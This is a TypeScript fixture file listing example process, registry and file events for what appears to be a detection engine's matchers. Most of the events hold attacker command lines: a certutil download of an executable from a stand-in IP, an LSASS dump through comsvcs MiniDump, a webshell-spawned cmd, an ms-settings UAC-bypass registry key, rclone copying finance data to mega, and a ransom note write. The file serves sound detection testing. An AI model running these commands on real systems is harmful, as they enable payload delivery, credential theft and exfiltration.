// The example EVENTS are product fixtures (they exercise the engine's
// matchers); only the button label travels in the dictionary, bound to
// the fixture by index (deep parity keeps the two lists aligned).
export const EXAMPLES: { event: Record<string, unknown> }[] = [
  {
    event: { type: 'process.create', host: 'LAB-WKS-01', user: 'CORP\\ana', process: { pid: 4321, name: 'certutil.exe', command_line: 'certutil.exe -urlcache -split -f http://203.0.113.9/p.exe C:\\Users\\Public\\p.exe' } },
  },
  {
    event: { type: 'process.create', host: 'LAB-WKS-01', process: { pid: 4400, name: 'rundll32.exe', command_line: 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 744 C:\\Temp\\l.dmp full' } },
  },
  {
    event: { type: 'process.create', host: 'WEB-01', process: { pid: 5100, name: 'cmd.exe', command_line: 'cmd.exe /c whoami' }, enrichment: { parent_name: 'w3wp.exe' } },
  },
  {
    event: { type: 'registry.set', host: 'LAB-WKS-01', registry: { key: 'HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command', value_name: '(Default)', value: 'cmd.exe', operation: 'SetValue' } },
  },
  {
    event: { type: 'process.create', host: 'FILE-01', process: { pid: 6100, name: 'rclone.exe', command_line: 'rclone.exe copy D:\\Finanzas mega:backup' } },
  },
  {
    event: { type: 'file.write', host: 'LAB-WKS-01', process: { pid: 7000, name: 'svchost.exe' }, file: { path: 'C:\\Users\\ana\\Documents\\HOW_TO_DECRYPT_FILES.txt' } },
  },
  {
    event: { type: 'process.create', host: 'LAB-WKS-01', process: { pid: 8000, name: 'notepad.exe', command_line: 'notepad.exe todo.txt' } },
  },
]
